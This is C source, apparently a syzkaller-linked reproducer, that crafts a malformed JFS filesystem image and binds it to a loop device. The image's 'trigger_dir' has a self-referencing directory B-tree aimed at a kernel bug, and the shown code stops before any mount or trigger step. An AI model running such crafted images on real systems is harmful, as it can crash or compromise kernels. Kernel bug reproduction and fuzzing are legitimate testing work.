// https://syzkaller.appspot.com/bug?id=497f1d2b49aba2feb9eddad45047cd3e9f3f80c5
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdbool.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <linux/loop.h>
#include <linux/fs.h>
#include <endian.h>

#define PSIZE           4096
#define SUPER1_OFF      0x8000
#define AIMAP_OFF       0x9000
#define AITBL_OFF       0xB000
#define SUPER2_OFF      0xF000
#define BMAP_OFF        0x10000
#define IMAP_CTL_OFF    (21 * 4096)
#define IMAP_IAG_OFF    (22 * 4096)
#define B_INO           24
#define EXT0_OFF        (B_INO * 4096)
#define LOG_OFF         (40 * 4096)

#define JFS_GROUPCOMMIT 0x00000100
#define JFS_LAZYCOMMIT  0x00000200
#define JFS_INLINELOG   0x00000800
#define JFS_BAD_SAIT    0x00010000
#define JFS_LINUX       0x10000000

#define BT_ROOT         0x01
#define BT_LEAF         0x02
#define BT_INTERNAL     0x04
#define BT_RIGHTMOST    0x10
#define BT_LEFTMOST     0x20
#define DXD_INDEX       0x80

#define L2BPERDMAP      13
#define L2LPERCTL       10
#define LPERCTL         1024
#define CTLLEAFIND      341
#define CTLTREESIZE     1365
#define NOFREE          (-1)

#define LPERDMAP        256
#define L2LPERDMAP      8
#define LEAFIND         85
#define TREESIZE        341
#define BUDMIN          5

#define XTROOTINITSLOT  10
#define XTROOTMAXSLOT   18
#define XTENTRYSTART    2
#define DTPAGEMAXSLOT   128

#define LOGMAGIC        0x87654321
#define LOGVERSION      1
#define LOGREDONE       1
#define LOG_SYNCPT      0x4000
#define LOGPHDRSIZE     8
#define LOGRDSIZE       36

typedef struct {
	uint32_t len_addr;
	uint32_t addr2;
} pxd_t;

static inline void PXDlength(pxd_t *pxd, uint32_t len)
{
	pxd->len_addr = (pxd->len_addr & htole32(~0xffffff)) | htole32(len & 0xffffff);
}

static inline void PXDaddress(pxd_t *pxd, uint64_t addr)
{
	pxd->len_addr = (pxd->len_addr & htole32(0xffffff)) | htole32(((addr >> 32) & 0xff) << 24);
	pxd->addr2 = htole32(addr & 0xffffffff);
}

typedef struct {
	uint8_t flag;
	uint8_t rsvrd[2];
	uint8_t off1;
	uint32_t off2;
	pxd_t loc;
} xad_t;

static inline void XADoffset(xad_t *xad, uint64_t offset64)
{
	xad->off1 = (offset64 >> 32) & 0xff;
	xad->off2 = htole32(offset64 & 0xffffffff);
}

struct xtheader {
	uint64_t next;
	uint64_t prev;
	uint8_t flag;
	uint8_t rsrvd1;
	uint16_t nextindex;
	uint16_t maxentry;
	uint16_t rsrvd2;
	pxd_t self;
};

typedef union {
	struct xtheader header;
	xad_t xad[XTROOTMAXSLOT];
} xtroot_t;

struct dtslot {
	int8_t next;
	int8_t cnt;
	uint16_t name[15];
};

typedef union {
	struct {
		uint8_t dasd[16];
		uint8_t flag;
		uint8_t nextindex;
		int8_t freecnt;
		int8_t freelist;
		uint32_t idotdot;
		int8_t stbl[8];
	} header;
	struct dtslot slot[9];
} dtroot_t;

struct idtentry {
	pxd_t xd;
	int8_t next;
	uint8_t namlen;
	uint16_t name[11];
};

struct ldtentry {
	uint32_t inumber;
	int8_t next;
	uint8_t namlen;
	uint16_t name[11];
	uint32_t index;
};

struct dtpage_header {
	uint64_t next;
	uint64_t prev;
	uint8_t flag;
	uint8_t nextindex;
	int8_t freecnt;
	int8_t freelist;
	uint8_t maxslot;
	uint8_t stblindex;
	uint8_t rsrvd[2];
	pxd_t self;
};

typedef union {
	struct dtpage_header header;
	struct dtslot slot[128];
} dtpage_t;

struct dinode {
	uint32_t di_inostamp;
	uint32_t di_fileset;
	uint32_t di_number;
	uint32_t di_gen;
	pxd_t di_ixpxd;
	uint64_t di_size;
	uint64_t di_nblocks;
	uint32_t di_nlink;
	uint32_t di_uid;
	uint32_t di_gid;
	uint32_t di_mode;
	uint32_t di_atime[2];
	uint32_t di_ctime[2];
	uint32_t di_mtime[2];
	uint32_t di_otime[2];
	uint8_t di_acl[16];
	uint8_t di_ea[16];
	uint32_t di_next_index;
	uint32_t di_acltype;
	uint8_t di_ext[384];
};

struct jfs_superblock {
	char s_magic[4];
	uint32_t s_version;
	uint64_t s_size;
	uint32_t s_bsize;
	uint16_t s_l2bsize;
	uint16_t s_l2bfactor;
	uint32_t s_pbsize;
	uint16_t s_l2pbsize;
	uint16_t pad;
	uint32_t s_agsize;
	uint32_t s_flag;
	uint32_t s_state;
	uint32_t s_compress;
	pxd_t s_ait2;
	pxd_t s_aim2;
	uint32_t s_logdev;
	uint32_t s_logserial;
	pxd_t s_logpxd;
	pxd_t s_fsckpxd;
	uint32_t s_time[2];
	uint32_t s_fsckloglen;
	int8_t s_fscklog;
	char s_fpack[11];
	uint64_t s_xsize;
	pxd_t s_xfsckpxd;
	pxd_t s_xlogpxd;
	uint8_t s_uuid[16];
};

struct dbmap_disk {
	uint64_t dn_mapsize;
	uint64_t dn_nfree;
	uint32_t dn_l2nbperpage;
	uint32_t dn_numag;
	uint32_t dn_maxlevel;
	uint32_t dn_maxag;
	uint32_t dn_agpref;
	uint32_t dn_aglevel;
	uint32_t dn_agheight;
	uint32_t dn_agwidth;
	uint32_t dn_agstart;
	uint32_t dn_agl2size;
	uint64_t dn_agfree[128];
	uint64_t dn_agsize;
	int8_t dn_maxfreebud;
	uint8_t pad[3007];
};

struct dmapctl {
	uint32_t nleafs;
	uint32_t l2nleafs;
	uint32_t leafidx;
	uint32_t height;
	int8_t budmin;
	int8_t stree[CTLTREESIZE];
	uint8_t pad[2714];
};

struct dmaptree {
	uint32_t nleafs;
	uint32_t l2nleafs;
	uint32_t leafidx;
	uint32_t height;
	int8_t budmin;
	int8_t stree[TREESIZE];
	uint8_t pad[2];
};

struct dmap {
	uint32_t nblocks;
	uint32_t nfree;
	uint64_t start;
	struct dmaptree tree;
	uint8_t pad[1672];
	uint32_t wmap[256];
	uint32_t pmap[256];
};

struct iagctl_disk {
	uint32_t inofree;
	uint32_t extfree;
	uint32_t numinos;
	uint32_t numfree;
};

struct dinomap_disk {
	uint32_t in_freeiag;
	uint32_t in_nextiag;
	uint32_t in_numinos;
	uint32_t in_numfree;
	uint32_t in_nbperiext;
	uint32_t in_l2nbperiext;
	uint32_t in_diskblock;
	uint32_t in_maxag;
	uint8_t pad[2016];
	struct iagctl_disk in_agctl[128];
};

struct iag {
	uint64_t agstart;
	uint32_t iagnum;
	uint32_t inofreefwd;
	uint32_t inofreeback;
	uint32_t extfreefwd;
	uint32_t extfreeback;
	uint32_t iagfree;
	uint32_t inosmap[4];
	uint32_t extsmap[4];
	uint32_t nfreeinos;
	uint32_t nfreeexts;
	uint8_t pad[1976];
	uint32_t wmap[128];
	uint32_t pmap[128];
	pxd_t inoext[128];
};

struct logsuper {
	uint32_t magic;
	uint32_t version;
	uint32_t serial;
	uint32_t size;
	uint32_t bsize;
	uint32_t l2bsize;
	uint32_t flag;
	uint32_t state;
	uint32_t end;
	uint8_t uuid[16];
	char label[16];
	uint8_t active[2048];
};

struct logpage {
	struct {
		uint32_t page;
		uint16_t rsrvd;
		uint16_t eor;
	} h;
	uint32_t data[4096 / 4 - 4];
	struct {
		uint32_t page;
		uint16_t rsrvd;
		uint16_t eor;
	} t;
};

struct lrd {
	uint32_t logtid;
	uint32_t backchain;
	uint16_t type;
	uint16_t length;
	uint32_t aggregate;
	union {
		struct {
			uint32_t sync;
		} syncpt;
		uint8_t pad[20];
	} log;
};

static void init_dmapctl(struct dmapctl *dcp, int level)
{
	memset(dcp, 0, sizeof(*dcp));
	dcp->nleafs = htole32(LPERCTL);
	dcp->l2nleafs = htole32(L2LPERCTL);
	dcp->leafidx = htole32(CTLLEAFIND);
	dcp->height = htole32(5);
	dcp->budmin = L2BPERDMAP + L2LPERCTL * level;

	dcp->stree[CTLLEAFIND + 0] = 12;
	for (int i = 1; i < LPERCTL; i++)
		dcp->stree[CTLLEAFIND + i] = NOFREE;

	int child = CTLLEAFIND;
	for (int nparent = LPERCTL >> 2; nparent > 0; nparent >>= 2) {
		int parent = (child - 1) >> 2;
		for (int i = 0; i < nparent; i++) {
			int8_t *cp = &dcp->stree[child + i * 4];
			int8_t m = cp[0];
			if (cp[1] > m) m = cp[1];
			if (cp[2] > m) m = cp[2];
			if (cp[3] > m) m = cp[3];
			dcp->stree[parent + i] = m;
		}
		child = parent;
	}
}

static void init_dmap(struct dmap *dp, uint64_t start, uint32_t nblocks, uint32_t nfree)
{
	memset(dp, 0, sizeof(*dp));
	dp->nblocks = htole32(nblocks);
	dp->nfree = htole32(nfree);
	dp->start = htole64(start);
	dp->tree.nleafs = htole32(LPERDMAP);
	dp->tree.l2nleafs = htole32(L2LPERDMAP);
	dp->tree.leafidx = htole32(LEAFIND);
	dp->tree.height = htole32(4);
	dp->tree.budmin = BUDMIN;

	/* Mark blocks 0..103 allocated in dmap 0 */
	dp->wmap[0] = htole32(0xFFFFFFFF);
	dp->pmap[0] = htole32(0xFFFFFFFF);
	dp->tree.stree[LEAFIND + 0] = -1;

	dp->wmap[1] = htole32(0xFFFFFFFF);
	dp->pmap[1] = htole32(0xFFFFFFFF);
	dp->tree.stree[LEAFIND + 1] = -1;

	dp->wmap[2] = htole32(0xFFFFFFFF);
	dp->pmap[2] = htole32(0xFFFFFFFF);
	dp->tree.stree[LEAFIND + 2] = -1;

	dp->wmap[3] = htole32(0xFF000000);
	dp->pmap[3] = htole32(0xFF000000);
	dp->tree.stree[LEAFIND + 3] = 4;

	for (int i = 4; i < (int)(nblocks / 32); i++)
		dp->tree.stree[LEAFIND + i] = 5;

	for (int i = (int)(nblocks / 32); i < LPERDMAP; i++) {
		dp->wmap[i] = htole32(0xFFFFFFFF);
		dp->pmap[i] = htole32(0xFFFFFFFF);
		dp->tree.stree[LEAFIND + i] = -1;
	}

	int child = LEAFIND;
	for (int nparent = LPERDMAP >> 2; nparent > 0; nparent >>= 2) {
		int parent = (child - 1) >> 2;
		for (int i = 0; i < nparent; i++) {
			int8_t *cp = &dp->tree.stree[child + i * 4];
			int8_t m = cp[0];
			if (cp[1] > m) m = cp[1];
			if (cp[2] > m) m = cp[2];
			if (cp[3] > m) m = cp[3];
			dp->tree.stree[parent + i] = m;
		}
		child = parent;
	}
}

static void build_jfs_image(const char *path)
{
	int fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0666);
	if (fd < 0) {
		printf("[-] Failed to open image file %s: %s\n", path, strerror(errno));
		exit(1);
	}

	if (ftruncate(fd, 16 * 1024 * 1024) < 0) {
		printf("[-] Failed to ftruncate %s: %s\n", path, strerror(errno));
		close(fd);
		exit(1);
	}

	/* 1. Superblocks */
	struct jfs_superblock sb;
	memset(&sb, 0, sizeof(sb));
	memcpy(sb.s_magic, "JFS1", 4);
	sb.s_version = htole32(2);
	sb.s_size = htole64(4096);
	sb.s_bsize = htole32(4096);
	sb.s_l2bsize = htole16(12);
	sb.s_l2bfactor = htole16(3);
	sb.s_pbsize = htole32(512);
	sb.s_l2pbsize = htole16(9);
	sb.s_agsize = htole32(4096);
	/* JFS_LINUX only: DO NOT set JFS_DIR_INDEX so legacy directory traversal is used */
	sb.s_flag = htole32(JFS_GROUPCOMMIT | JFS_LAZYCOMMIT | JFS_BAD_SAIT | JFS_LINUX | JFS_INLINELOG);
	sb.s_state = 0;

	/* Inline log: 64 blocks starting at block 40 (blocks 40..103) */
	PXDlength(&sb.s_logpxd, 64);
	PXDaddress(&sb.s_logpxd, 40);

	if (pwrite(fd, &sb, sizeof(sb), SUPER1_OFF) != sizeof(sb)) {
		printf("[-] Failed to write primary superblock: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}
	if (pwrite(fd, &sb, sizeof(sb), SUPER2_OFF) != sizeof(sb)) {
		printf("[-] Failed to write secondary superblock: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	/* 2. Aggregate Inode Table at AITBL_OFF (0xB000, block 11) */
	struct dinode di_agg;
	memset(&di_agg, 0, sizeof(di_agg));
	di_agg.di_fileset = htole32(1);
	di_agg.di_number = htole32(1);
	di_agg.di_nlink = htole32(1);
	di_agg.di_mode = htole32(0100644);
	di_agg.di_size = htole64(8192);
	di_agg.di_nblocks = htole64(2);
	PXDlength(&di_agg.di_ixpxd, 4);
	PXDaddress(&di_agg.di_ixpxd, 11);

	xtroot_t *xt_agg = (xtroot_t *)(di_agg.di_ext + 96);
	xt_agg->header.flag = DXD_INDEX | BT_ROOT | BT_LEAF;
	xt_agg->header.maxentry = htole16(XTROOTMAXSLOT);
	xt_agg->header.nextindex = htole16(3);
	XADoffset(&xt_agg->xad[2], 0);
	PXDlength(&xt_agg->xad[2].loc, 2);
	PXDaddress(&xt_agg->xad[2].loc, 9);

	if (pwrite(fd, &di_agg, sizeof(di_agg), AITBL_OFF + 1 * 512) != sizeof(di_agg)) {
		printf("[-] Failed to write AGGREGATE_I dinode: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	struct dinode di_bmap;
	memset(&di_bmap, 0, sizeof(di_bmap));
	di_bmap.di_fileset = htole32(1);
	di_bmap.di_number = htole32(2);
	di_bmap.di_nlink = htole32(1);
	di_bmap.di_mode = htole32(0100644);
	di_bmap.di_size = htole64(5 * 4096);
	di_bmap.di_nblocks = htole64(5);
	PXDlength(&di_bmap.di_ixpxd, 4);
	PXDaddress(&di_bmap.di_ixpxd, 11);

	xtroot_t *xt_bmap = (xtroot_t *)(di_bmap.di_ext + 96);
	xt_bmap->header.flag = DXD_INDEX | BT_ROOT | BT_LEAF;
	xt_bmap->header.maxentry = htole16(XTROOTMAXSLOT);
	xt_bmap->header.nextindex = htole16(3);
	XADoffset(&xt_bmap->xad[2], 0);
	PXDlength(&xt_bmap->xad[2].loc, 5);
	PXDaddress(&xt_bmap->xad[2].loc, 16);

	if (pwrite(fd, &di_bmap, sizeof(di_bmap), AITBL_OFF + 2 * 512) != sizeof(di_bmap)) {
		printf("[-] Failed to write BMAP_I dinode: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	/* Inode 16 (FILESYSTEM_I) at block 13 (AITBL_OFF + 2 * 4096 = 0xD000) */
	struct dinode di_fs;
	memset(&di_fs, 0, sizeof(di_fs));
	di_fs.di_fileset = htole32(1); /* AGGREGATE_I */
	di_fs.di_number = htole32(16);
	di_fs.di_nlink = htole32(1);
	di_fs.di_mode = htole32(0100644);
	di_fs.di_size = htole64(8192);
	di_fs.di_nblocks = htole64(2);
	PXDlength(&di_fs.di_ixpxd, 4);
	PXDaddress(&di_fs.di_ixpxd, 11);

	xtroot_t *xt_fs = (xtroot_t *)(di_fs.di_ext + 96);
	xt_fs->header.flag = DXD_INDEX | BT_ROOT | BT_LEAF;
	xt_fs->header.maxentry = htole16(XTROOTMAXSLOT);
	xt_fs->header.nextindex = htole16(4);
	XADoffset(&xt_fs->xad[2], 0);
	PXDlength(&xt_fs->xad[2].loc, 1);
	PXDaddress(&xt_fs->xad[2].loc, 21);
	XADoffset(&xt_fs->xad[3], 1);
	PXDlength(&xt_fs->xad[3].loc, 1);
	PXDaddress(&xt_fs->xad[3].loc, 22);

	if (pwrite(fd, &di_fs, sizeof(di_fs), AITBL_OFF + 2 * 4096) != sizeof(di_fs)) {
		printf("[-] Failed to write FILESYSTEM_I dinode: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	/* 3. AIMAP at physical blocks 9..10 */
	struct dinomap_disk aimap_ctl;
	memset(&aimap_ctl, 0, sizeof(aimap_ctl));
	aimap_ctl.in_freeiag = htole32(0xFFFFFFFF);
	aimap_ctl.in_nextiag = htole32(1);
	aimap_ctl.in_numinos = htole32(32);
	aimap_ctl.in_numfree = 0;
	aimap_ctl.in_nbperiext = htole32(4);
	aimap_ctl.in_l2nbperiext = htole32(2);
	aimap_ctl.in_agctl[0].inofree = htole32(0xFFFFFFFF);
	aimap_ctl.in_agctl[0].extfree = htole32(0xFFFFFFFF);
	aimap_ctl.in_agctl[0].numinos = htole32(32);
	aimap_ctl.in_agctl[0].numfree = 0;

	if (pwrite(fd, &aimap_ctl, sizeof(aimap_ctl), 9 * 4096) != sizeof(aimap_ctl)) {
		printf("[-] Failed to write AIMAP ctl: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	struct iag aimap_iag;
	memset(&aimap_iag, 0, sizeof(aimap_iag));
	aimap_iag.inofreefwd = htole32(0xFFFFFFFF);
	aimap_iag.inofreeback = htole32(0xFFFFFFFF);
	aimap_iag.extfreefwd = htole32(0xFFFFFFFF);
	aimap_iag.extfreeback = htole32(0xFFFFFFFF);
	aimap_iag.iagfree = htole32(0xFFFFFFFF);
	aimap_iag.nfreeexts = htole32(127);
	PXDlength(&aimap_iag.inoext[0], 4);
	PXDaddress(&aimap_iag.inoext[0], 11);
	aimap_iag.wmap[0] = htole32(0xFFFFFFFF);
	aimap_iag.pmap[0] = htole32(0xFFFFFFFF);

	if (pwrite(fd, &aimap_iag, sizeof(aimap_iag), 10 * 4096) != sizeof(aimap_iag)) {
		printf("[-] Failed to write AIMAP IAG: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	/* 4. Block Allocation Map (BMAP) at physical blocks 16..20 */
	struct dbmap_disk dbm;
	memset(&dbm, 0, sizeof(dbm));
	dbm.dn_mapsize = htole64(4096);
	dbm.dn_nfree = htole64(3992);
	dbm.dn_l2nbperpage = 0;
	dbm.dn_numag = htole32(1);
	dbm.dn_agwidth = htole32(1);
	dbm.dn_agstart = htole32(CTLLEAFIND); /* 341: leaf 0 of L0 dmapctl */
	dbm.dn_agl2size = htole32(12);
	dbm.dn_agfree[0] = htole64(3992);
	dbm.dn_agsize = htole64(4096);
	dbm.dn_maxfreebud = 12;

	if (pwrite(fd, &dbm, sizeof(dbm), 16 * 4096) != sizeof(dbm)) {
		printf("[-] Failed to write BMAP descriptor: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	struct dmapctl dcp;
	init_dmapctl(&dcp, 2);
	if (pwrite(fd, &dcp, sizeof(dcp), 17 * 4096) != sizeof(dcp)) {
		printf("[-] Failed to write L2 dmapctl: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}
	init_dmapctl(&dcp, 1);
	if (pwrite(fd, &dcp, sizeof(dcp), 18 * 4096) != sizeof(dcp)) {
		printf("[-] Failed to write L1 dmapctl: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}
	init_dmapctl(&dcp, 0);
	if (pwrite(fd, &dcp, sizeof(dcp), 19 * 4096) != sizeof(dcp)) {
		printf("[-] Failed to write L0 dmapctl: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	struct dmap dp;
	init_dmap(&dp, 0, 4096, 3992);
	if (pwrite(fd, &dp, sizeof(dp), 20 * 4096) != sizeof(dp)) {
		printf("[-] Failed to write dmap 0: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	/* 5. Filesystem IMAP at physical blocks 21..22 */
	struct dinomap_disk imap_ctl;
	memset(&imap_ctl, 0, sizeof(imap_ctl));
	imap_ctl.in_freeiag = htole32(0xFFFFFFFF);
	imap_ctl.in_nextiag = htole32(1);
	imap_ctl.in_numinos = htole32(32);
	imap_ctl.in_numfree = htole32(26);
	imap_ctl.in_nbperiext = htole32(4);
	imap_ctl.in_l2nbperiext = htole32(2);
	imap_ctl.in_agctl[0].inofree = htole32(0);
	imap_ctl.in_agctl[0].extfree = htole32(0xFFFFFFFF);
	imap_ctl.in_agctl[0].numinos = htole32(32);
	imap_ctl.in_agctl[0].numfree = htole32(26);

	if (pwrite(fd, &imap_ctl, sizeof(imap_ctl), IMAP_CTL_OFF) != sizeof(imap_ctl)) {
		printf("[-] Failed to write IMAP ctl: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	struct iag imap_iag;
	memset(&imap_iag, 0, sizeof(imap_iag));
	imap_iag.inofreefwd = htole32(0xFFFFFFFF);
	imap_iag.inofreeback = htole32(0xFFFFFFFF);
	imap_iag.extfreefwd = htole32(0xFFFFFFFF);
	imap_iag.extfreeback = htole32(0xFFFFFFFF);
	imap_iag.iagfree = htole32(0xFFFFFFFF);
	imap_iag.nfreeinos = htole32(26);
	imap_iag.nfreeexts = htole32(127);

	PXDlength(&imap_iag.inoext[0], 4);
	PXDaddress(&imap_iag.inoext[0], B_INO);

	/* Allocated inodes in extent 0: 0, 1 (reserved), 2 (ROOT_I), 3 (trigger_dir), 4 (warmup_dir), 8 ("w")
	 * 0xF8800000 = bits 0, 1, 2, 3, 4, 8. Inode 5 is the first free bit.
	 * pmap MUST equal wmap (no corrupt mismatch).
	 */
	imap_iag.wmap[0] = htole32(0xF8800000U);
	imap_iag.pmap[0] = htole32(0xF8800000U);

	imap_iag.inosmap[0] = htole32(0x7FFFFFFF);
	imap_iag.inosmap[1] = imap_iag.inosmap[2] = imap_iag.inosmap[3] = htole32(0xFFFFFFFF);

	imap_iag.extsmap[0] = htole32(0x7FFFFFFF);
	imap_iag.extsmap[1] = imap_iag.extsmap[2] = imap_iag.extsmap[3] = htole32(0xFFFFFFFF);

	if (pwrite(fd, &imap_iag, sizeof(imap_iag), IMAP_IAG_OFF) != sizeof(imap_iag)) {
		printf("[-] Failed to write IMAP IAG: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	/* 6. Inode Extent 0 at physical block B_INO (24..27) */
	/* 6a. Block B_INO + 0 (physical block 24) */
	uint8_t blk24[PSIZE];
	memset(blk24, 0, sizeof(blk24));

	/* [0x000, 0x180): dtpage_t leaf for trigger_dir (reusing reserved dinodes 0 & 1) */
	dtpage_t *dtp = (dtpage_t *)blk24;
	dtp->header.flag = BT_LEAF | BT_LEFTMOST | BT_RIGHTMOST;
	dtp->header.nextindex = 0;
	dtp->header.freecnt = 10;
	dtp->header.freelist = 2;
	dtp->header.maxslot = DTPAGEMAXSLOT; /* 128 */
	dtp->header.stblindex = 1;
	PXDlength(&dtp->header.self, 1);
	PXDaddress(&dtp->header.self, B_INO);
	for (int i = 2; i < 11; i++) {
		dtp->slot[i].next = i + 1;
		dtp->slot[i].cnt = 1;
	}
	dtp->slot[11].next = -1;
	dtp->slot[11].cnt = 1;

	/* 0x400 (ino = 2, ROOT_I): inline directory containing "trigger_dir" (ino 3) and "warmup_dir" (ino 4) */
	struct dinode *di_root = (struct dinode *)(blk24 + 0x400);
	di_root->di_fileset = htole32(16);
	di_root->di_number = htole32(2);
	di_root->di_nlink = htole32(2);
	di_root->di_mode = htole32(0040755);
	di_root->di_size = htole64(1);
	PXDlength(&di_root->di_ixpxd, 4);
	PXDaddress(&di_root->di_ixpxd, B_INO);

	dtroot_t *dt_root = (dtroot_t *)(di_root->di_ext + 96);
	dt_root->header.flag = DXD_INDEX | BT_ROOT | BT_LEAF;
	dt_root->header.idotdot = htole32(2);
	dt_root->header.nextindex = 2;
	dt_root->header.freecnt = 6;
	dt_root->header.freelist = 3;
	dt_root->header.stbl[0] = 1; /* trigger_dir */
	dt_root->header.stbl[1] = 2; /* warmup_dir */

	struct ldtentry *e1 = (struct ldtentry *)&dt_root->slot[1];
	e1->inumber = htole32(3);
	e1->next = -1;
	e1->namlen = 11;
	const char *n1 = "trigger_dir";
	for (int i = 0; i < 11; i++)
		e1->name[i] = htole16(n1[i]);

	struct ldtentry *e2 = (struct ldtentry *)&dt_root->slot[2];
	e2->inumber = htole32(4);
	e2->next = -1;
	e2->namlen = 10;
	const char *n2 = "warmup_dir";
	for (int i = 0; i < 10; i++)
		e2->name[i] = htole16(n2[i]);

	for (int i = 3; i < 8; i++)
		dt_root->slot[i].next = i + 1;
	dt_root->slot[8].next = -1;

	/* 0x600 (ino = 3, trigger_dir): directory with external leaf pointing to block B_INO */
	struct dinode *di_trig = (struct dinode *)(blk24 + 0x600);
	di_trig->di_fileset = htole32(16);
	di_trig->di_number = htole32(3);
	di_trig->di_nlink = htole32(2);
	di_trig->di_mode = htole32(0040755);
	di_trig->di_size = htole64(4096);
	di_trig->di_nblocks = htole64(1);
	PXDlength(&di_trig->di_ixpxd, 4);
	PXDaddress(&di_trig->di_ixpxd, B_INO);

	dtroot_t *dt_trig = (dtroot_t *)(di_trig->di_ext + 96);
	dt_trig->header.flag = BT_ROOT | BT_INTERNAL; /* 0x05 */
	dt_trig->header.idotdot = htole32(2);
	dt_trig->header.nextindex = 1;
	dt_trig->header.freecnt = 7;
	dt_trig->header.freelist = 2;
	dt_trig->header.stbl[0] = 1;

	struct idtentry *idte = (struct idtentry *)&dt_trig->slot[1];
	PXDlength(&idte->xd, 1);
	PXDaddress(&idte->xd, B_INO);
	idte->next = -1;
	idte->namlen = 1;
	idte->name[0] = htole16('Z');

	for (int i = 2; i < 8; i++)
		dt_trig->slot[i].next = i + 1;
	dt_trig->slot[8].next = -1;

	/* 0x800 (ino = 4, warmup_dir): inline directory containing "w" (ino 8) */
	struct dinode *di_warm = (struct dinode *)(blk24 + 0x800);
	di_warm->di_fileset = htole32(16);
	di_warm->di_number = htole32(4);
	di_warm->di_nlink = htole32(2);
	di_warm->di_mode = htole32(0040755);
	di_warm->di_size = htole64(1);
	PXDlength(&di_warm->di_ixpxd, 4);
	PXDaddress(&di_warm->di_ixpxd, B_INO);

	dtroot_t *dt_warm = (dtroot_t *)(di_warm->di_ext + 96);
	dt_warm->header.flag = DXD_INDEX | BT_ROOT | BT_LEAF;
	dt_warm->header.idotdot = htole32(2);
	dt_warm->header.nextindex = 1;
	dt_warm->header.freecnt = 7;
	dt_warm->header.freelist = 2;
	dt_warm->header.stbl[0] = 1;

	struct ldtentry *ew = (struct ldtentry *)&dt_warm->slot[1];
	ew->inumber = htole32(8);
	ew->next = -1;
	ew->namlen = 1;
	ew->name[0] = htole16('w');

	for (int i = 2; i < 8; i++)
		dt_warm->slot[i].next = i + 1;
	dt_warm->slot[8].next = -1;

	/* 0xA00 (ino = 5): FREE for symlink allocation */
	/* 0xC00, 0xE00 (ino = 6, 7): FREE */

	if (pwrite(fd, blk24, sizeof(blk24), EXT0_OFF) != sizeof(blk24)) {
		printf("[-] Failed to write block B_INO+0: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	/* 6b. Block B_INO + 1 (physical block 25): dinode 8 ("w") */
	uint8_t blk25[PSIZE];
	memset(blk25, 0, sizeof(blk25));

	struct dinode *di_w = (struct dinode *)blk25;
	di_w->di_fileset = htole32(16);
	di_w->di_number = htole32(8);
	di_w->di_nlink = htole32(1);
	di_w->di_mode = htole32(0100644);
	di_w->di_size = 0;
	di_w->di_nblocks = 0;
	PXDlength(&di_w->di_ixpxd, 4);
	PXDaddress(&di_w->di_ixpxd, B_INO);

	xtroot_t *xt_w = (xtroot_t *)(di_w->di_ext + 96);
	xt_w->header.flag = DXD_INDEX | BT_ROOT | BT_LEAF;
	xt_w->header.maxentry = htole16(XTROOTINITSLOT);
	xt_w->header.nextindex = htole16(XTENTRYSTART);

	if (pwrite(fd, blk25, sizeof(blk25), (B_INO + 1) * 4096) != sizeof(blk25)) {
		printf("[-] Failed to write block B_INO+1: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	/* 7. Format inline log at blocks 40..103 (64 blocks) */
	uint32_t log_start = 40;
	uint32_t log_blocks = 64;

	struct logsuper ls;
	memset(&ls, 0, sizeof(ls));
	ls.magic = htole32(LOGMAGIC);
	ls.version = htole32(LOGVERSION);
	ls.serial = htole32(1);
	ls.size = htole32(log_blocks);
	ls.bsize = htole32(4096);
	ls.l2bsize = htole16(12);
	ls.state = htole32(LOGREDONE);
	ls.end = htole32(2 * 4096 + LOGPHDRSIZE + LOGRDSIZE);

	if (pwrite(fd, &ls, sizeof(ls), (log_start + 1) * 4096) != sizeof(ls)) {
		printf("[-] Failed to write logsuper: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	struct logpage lp;
	memset(&lp, 0, sizeof(lp));
	lp.h.page = lp.t.page = htole32(log_blocks - 3);
	lp.h.eor = lp.t.eor = htole16(LOGPHDRSIZE + LOGRDSIZE);

	struct lrd *lrd_p = (struct lrd *)&lp.data;
	lrd_p->logtid = 0;
	lrd_p->backchain = 0;
	lrd_p->type = htole16(LOG_SYNCPT);
	lrd_p->length = 0;
	lrd_p->log.syncpt.sync = 0;

	if (pwrite(fd, &lp, sizeof(lp), (log_start + 2) * 4096) != sizeof(lp)) {
		printf("[-] Failed to write logpage 2: %s\n", strerror(errno));
		close(fd);
		exit(1);
	}

	close(fd);
	printf("[+] Successfully built crafted JFS image: %s\n", path);
}

static int setup_loop(const char *img_path, char *out_dev, size_t out_dev_sz)
{
	int img_fd = open(img_path, O_RDWR);
	if (img_fd < 0) {
		printf("[-] Failed to open image %s: %s\n", img_path, strerror(errno));
		return -1;
	}

	int ctrl_fd = open("/dev/loop-control", O_RDWR);
	if (ctrl_fd < 0) {
		printf("[-] Failed to open /dev/loop-control: %s\n", strerror(errno));
		close(img_fd);
		return -1;
	}

	int dev_nr = ioctl(ctrl_fd, LOOP_CTL_GET_FREE);
	close(ctrl_fd);
	if (dev_nr < 0) {
		printf("[-] Failed LOOP_CTL_GET_FREE: %s\n", strerror(errno));
		close(img_fd);
		return -1;
	}

	snprintf(out_dev, out_dev_sz, "/dev/loop%d", dev_nr);

	int lfd = open(out_dev, O_RDWR);
	if (lfd < 0) {
		printf("[-] Failed to open %s: %s\n", out_dev, strerror(errno));
		close(img_fd);
		return -1;
	}

	if (ioctl(lfd, LOOP_SET_FD, img_fd) < 0) {
		printf("[-] Failed LOOP_SET_FD on %s: %s\n", out_dev, strerror(errno));
		close(lfd);
		close(img_fd);
		return -1;
	}

	close(lfd);
	close(img_fd);

	printf("[+] Associated %s with %s (dev_nr %d)\n", img_path, out_dev, dev_nr);
	return 0;
}

